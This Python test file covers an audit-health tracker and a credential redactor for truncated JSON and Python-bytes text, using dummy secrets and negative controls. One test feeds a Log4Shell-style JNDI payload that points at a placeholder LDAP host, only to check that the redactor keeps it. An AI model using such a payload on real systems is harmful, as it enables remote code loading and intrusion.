"""The texts of the audit health (SS-43, SS-17) and a cut JSON value (L-10)."""

from __future__ import annotations

from datetime import UTC, datetime, timedelta

import pytest
from soc_ai.audit.redact import redact_value
from soc_ai.audit.write_health import RECENT_FAILURE_S, AuditWriteHealth

from tests.scaling import LINEAR_BOUND, SCALE_STEP, cpu_seconds, scaling

_START = datetime(2026, 12, 24, 21, 55, 40, tzinfo=UTC)


def _record() -> tuple[AuditWriteHealth, dict[str, datetime]]:
    now = {"t": _START}
    return AuditWriteHealth(clock=lambda: now["t"]), now


# ── SS-43: a retry of a waiting record is no new write ────────────────────────


def test_a_failed_retry_is_not_counted_as_a_write() -> None:
    record, _now = _record()
    for _ in range(2):
        record.note_failure("unreachable", aborted=False, lost=False)
    for _ in range(3):
        record.note_failure("unreachable", aborted=False, lost=False, retry=True)
    assert "The last 2 audit writes failed." in record.describe()
    # The state and the alarm still read each failure.
    assert record.consecutive_failures == 5
    assert record.state() == "failing"


def test_one_failed_write_and_its_retries_still_start_the_alarm() -> None:
    """NEGATIVE CONTROL. With no new write, only the retries show that the fault lasts."""
    record, now = _record()
    record.note_failure("unreachable", aborted=False, lost=False)
    assert not record.sustained_failure()
    now["t"] = _START + timedelta(seconds=61)
    record.note_failure("unreachable", aborted=False, lost=False, retry=True)
    assert record.sustained_failure()
    assert "The last 1 audit write failed." in record.describe()


def test_a_success_clears_the_count_of_the_retries() -> None:
    record, _now = _record()
    record.note_failure("unreachable", aborted=False, lost=False)
    record.note_failure("unreachable", aborted=False, lost=False, retry=True)
    record.note_ok()
    for _ in range(3):
        record.note_failure("unreachable", aborted=False, lost=False)
    assert "The last 3 audit writes failed." in record.describe()


def test_a_series_of_retries_only_reads_as_one_write() -> None:
    record, _now = _record()
    for _ in range(4):
        record.note_failure("unreachable", aborted=False, lost=False, retry=True)
    assert "The last 1 audit write failed." in record.describe()


# ── SS-17: the amber hour states its end ──────────────────────────────────────

_ENDS = "This state ends at 2026-12-24 22:55 UTC if no audit write fails before then."


def test_the_recovered_state_names_its_end() -> None:
    record, now = _record()
    record.note_failure("unreachable", aborted=True)
    assert "This state ends" not in record.describe()
    now["t"] = _START + timedelta(minutes=5)
    record.note_ok()
    assert record.kind() == "recovered"
    assert _ENDS in record.describe()
    # A second failure moves the end.
    now["t"] = _START + timedelta(minutes=10)
    record.note_failure("unreachable", aborted=True)
    record.note_ok()
    assert "This state ends at 2026-12-24 23:05 UTC" in record.describe()


def test_the_end_goes_when_the_state_is_ok() -> None:
    record, now = _record()
    record.note_failure("unreachable", aborted=True)
    record.note_ok()
    now["t"] = _START + timedelta(seconds=RECENT_FAILURE_S)
    assert record.state() == "degraded"
    now["t"] += timedelta(seconds=1)
    assert record.state() == "ok"
    assert "This state ends" not in record.describe()


def test_the_fallback_names_no_end() -> None:
    """The fallback ends when the grid has a free shard, and not at a time."""
    record, _now = _record()
    record.note_failure("shard_limit", aborted=True)
    record.note_ok()
    record.note_fallback("soc-ai-audit-2026.12.07", "soc-ai-audit-2026.12")
    assert "This state ends" not in record.describe()


# ── L-10: a credential at the start of a value of a cut JSON text ─────────────

_BASIC = "dXNlcjpwYXNzd29yZA"


def _redacted(text: str) -> str:
    return str(redact_value({"arguments": text})[0]["arguments"])


@pytest.mark.parametrize(
    ("text", "secret"),
    [
        ('{"payload": "Authorization: Basic ' + _BASIC, _BASIC),
        ('{"payload": "Cookie: sid=abc123secret; b=2", "host": "a", "x": ', "abc123secret"),
        ('{"payload":"Set-Cookie: sid=abc123secret", "x', "abc123secret"),
        ('{"lines": ["X-Vault-Token: abc123secret", "x", ', "abc123secret"),
        ('{"lines": ["GET / HTTP/1.1", "Cookie: sid=abc123secret", ', "abc123secret"),
        ("{'payload': 'Cookie: sid=abc123secret', 'x", "abc123secret"),
        ('{"m": "{\\"payload\\": \\"Authorization: Basic ' + _BASIC + '\\", \\"q', _BASIC),
        ('{"payload": "PASS abc123secret", "x', "abc123secret"),
        ('{"payload": "a1 LOGIN bob abc123secret", "x', "abc123secret"),
        # A quote inside the value does not end it.
        (
            '{"payload": "Authorization: Digest username=\\"bob\\", nonce=\\"abc123secret\\"", "x',
            "abc123secret",
        ),
        # An escaped tab, or another escaped space, before the name.
        ('{"payload": "\\tCookie: sid=abc123secret", "x', "abc123secret"),
        ('{"payload": " \\t \\tCookie: sid=abc123secret", "x', "abc123secret"),
        ('{"payload": "\\tPASS abc123secret", "x', "abc123secret"),
        ('{"payload": "\\u0009Cookie: sid=abc123secret", "x', "abc123secret"),
        ('{"m": "{\\"p\\": \\"\\\\tCookie: sid=abc123secret\\", \\"q', "abc123secret"),
        ('{"payload": "GET / HTTP/1.1\\r\\n\\tCookie: sid=abc123secret", "x', "abc123secret"),
        ("\\tCookie: sid=abc123secret", "abc123secret"),
        # The text of Python bytes, and of a Python call.
        ("{'payload': b'Cookie: sid=abc123secret', 'x", "abc123secret"),
        ("{'payload': b'\\tAuthorization:\\tBasic " + _BASIC + "', 'x", _BASIC),
        ("[b'Cookie: sid=abc123secret', 'x", "abc123secret"),
        ("b'Cookie: sid=abc123secret'", "abc123secret"),
        ("send(payload=b'Cookie: sid=abc123secret', x=1", "abc123secret"),
        ("send(payload='Cookie: sid=abc123secret', x=1", "abc123secret"),
        # The key names the credential, and the value is the text of Python bytes.
        ("{'Cookie': b'sid=abc123secret', 'x", "abc123secret"),
        ("{b'Cookie': [b'sid=abc123secret'], 'x", "abc123secret"),
        ("{'name': b'Cookie', 'value': b'sid=abc123secret', 'x", "abc123secret"),
        ("send(cookie=b'sid=abc123secret', x=1", "abc123secret"),
        # An escaped line break as a code, in upper and in lower case (review 2).
        ('{"p": "\\u000aCookie: sid=abc123secret", "x', "abc123secret"),
        ('{"p": "GET / HTTP/1.1\\u000D\\u000ACookie: sid=abc123secret", "x', "abc123secret"),
        ("{'p': 'a\\x0d\\x0aCookie: sid=abc123secret', 'x", "abc123secret"),
        ('{"m": "{\\"p\\": \\"\\\\u000aCookie: sid=abc123secret\\", \\"q', "abc123secret"),
        # The other prefixes of a Python text.
        ("{'p': rb'Cookie: sid=abc123secret', 'x", "abc123secret"),
        ("{'p': B\"Cookie: sid=abc123secret\", 'x", "abc123secret"),
        ("{'p': u'Cookie: sid=abc123secret', 'x", "abc123secret"),
        ("{'Cookie': rb'sid=abc123secret', 'x", "abc123secret"),
        ("send(cookie=u'sid=abc123secret', x=1", "abc123secret"),
        # A quote inside the text stands before the name.
        ('{"p":"\\"Cookie: sid=abc123secret\\"", "x', "abc123secret"),
        ('{"m": "{\\"p\\": \\"\\\\\\"Cookie: sid=abc123secret\\\\\\"\\", \\"q', "abc123secret"),
    ],
)
def test_a_credential_as_the_first_text_of_a_cut_json_value_leaves(text: str, secret: str) -> None:
    out = _redacted(text)
    assert secret not in out
    assert "credential removed" in out


@pytest.mark.parametrize(
    ("text", "secrets"),
    [
        # The wide start of the first value took the start of the second one with it, and
        # the text after the quote stayed (review 1 of ret-needs-you).
        ('{"m": "\\"PASS X-Api-Key: AAAsecret"BBBsecret', ["AAAsecret", "BBBsecret"]),
        ('{"p": "\\"PASS AAAsecret\nPASS BBBsecret{"p":"CCCsecret: ', ["AAAsecret", "CCCsecret"]),
        ('{"p": "\\"Authorization: Basic AAAsecret X-Api-Key: a{"m": "BBBsecret', ["BBBsecret"]),
        # The value of the header goes on after a comma, which ends a pair.
        ('{"p": "\\"X-Api-Key: AAAsecret, BBBsecret\\"", "x', ["AAAsecret", "BBBsecret"]),
        ("{'p': rb'X-Api-Key: AAAsecret; BBBsecret', 'x", ["AAAsecret", "BBBsecret"]),
    ],
)
def test_a_wide_start_keeps_no_value_that_the_narrow_one_masks(
    text: str, secrets: list[str]
) -> None:
    out = _redacted(text)
    assert [s for s in secrets if s in out] == []


@pytest.mark.parametrize("key", ["password", "cookie"])
def test_a_text_under_a_credential_key_leaves_as_a_whole(key: str) -> None:
    text = "AKIA" + "ABCDEFGHIJKLMNOP the rest\\u000aCookie: sid=abc123secret"
    out = redact_value({key: text})[0][key]
    assert "rest" not in out
    assert "abc123secret" not in out


def test_the_argument_of_another_command_takes_the_wide_patterns() -> None:
    """Only the argument of PASS is a credential as a whole."""
    out = redact_value({"command": "RETR", "arg": "a\\u000aCookie: sid=abc123secret"})[0]
    assert out["arg"].startswith("a\\u000aCookie: [credential removed")


@pytest.mark.parametrize("digits", ["9" * 12, "9" * 5000])
def test_a_mark_in_the_traffic_with_a_large_number_costs_nothing(digits: str) -> None:
    """The sender can write a mark. Its number is no size of a text."""
    mark = f"[credential removed, {digits} characters]"
    out = _redacted('{"p": "\\u000aCookie: ' + mark + ' abc123secret", "x')
    assert "abc123secret" not in out
    assert digits not in out


def test_a_value_with_an_earlier_mark_gets_one_mark() -> None:
    out = _redacted('{"p": "\\"X-Api-Key: 12345678, 87654321\\"", "x')
    assert out.count("[REDACTED:") + out.count("[credential removed") == 1


def test_the_rest_of_the_cut_text_stays() -> None:
    out = _redacted(
        '{"payload": "Cookie: sid=abc123secret\\r\\nHost: web01\\r\\n\\r\\n", "rule": "ET SCAN", "x'
    )
    assert out == (
        '{"payload": "Cookie: [credential removed, 16 characters]'
        '\\r\\nHost: web01\\r\\n\\r\\n", "rule": "ET SCAN", "x'
    )
    nested = _redacted(
        '{"m": "{\\"p\\": \\"Cookie: sid=abc123secret\\\\r\\\\nHost: web01\\", \\"q\\": 1'
    )
    assert "abc123secret" not in nested
    assert '\\\\r\\\\nHost: web01\\", \\"q\\": 1' in nested
    of_bytes = _redacted("{'p': b'\\tCookie: sid=abc123secret\\r\\nHost: web01', 'q': 'SCAN', 'x")
    assert of_bytes == (
        "{'p': b'\\tCookie: [credential removed, 16 characters]\\r\\nHost: web01', 'q': 'SCAN', 'x"
    )


@pytest.mark.parametrize(
    "text",
    [
        '{"note": "The Authorization: header is absent", "x',
        '{"note": "Host: web01", "rule": "Content-Type: text/html", "x',
        '{"status": "PASSED 3 checks", "x',
        '{"headers": {"accept": "a"}, "Cookie": ',
        '{"note": "\\tHost: web01", "path": "C:\\\\temp\\\\tools", "x',
        "{'payload': b'\\tHost: web01', 'x",
        '{"p": "\\u000aHost: web01", "q": "\\"Accept: text/html\\"", "x',
        "{'p': rb'Host: web01', 'q': u'SCAN', 'path': 'C:\\\\x0a\\\\tools', 'x",
    ],
)
def test_a_cut_text_with_no_credential_stays(text: str) -> None:
    """NEGATIVE CONTROLS."""
    assert _redacted(text) == text


def test_the_mark_of_an_exploit_stays() -> None:
    text = '{"payload": "Cookie: ${jndi:ldap://192.0.2.9/a}", "x'
    assert "${jndi:ldap://192.0.2.9/a}" in _redacted(text)


@pytest.mark.parametrize("part", ["rb'", '"\\"', "\\u000a", "\\", "bur'\\x0a ", ': u"\\"'])
def test_a_long_text_of_the_new_forms_takes_little_time(part: str) -> None:
    count = 80_000 // len(part)
    small, large = ('{"p": "' + part * n for n in (count // SCALE_STEP, count))
    assert scaling(_redacted, small, large, rounds=3) < LINEAR_BOUND
    assert cpu_seconds(_redacted, large) < 5
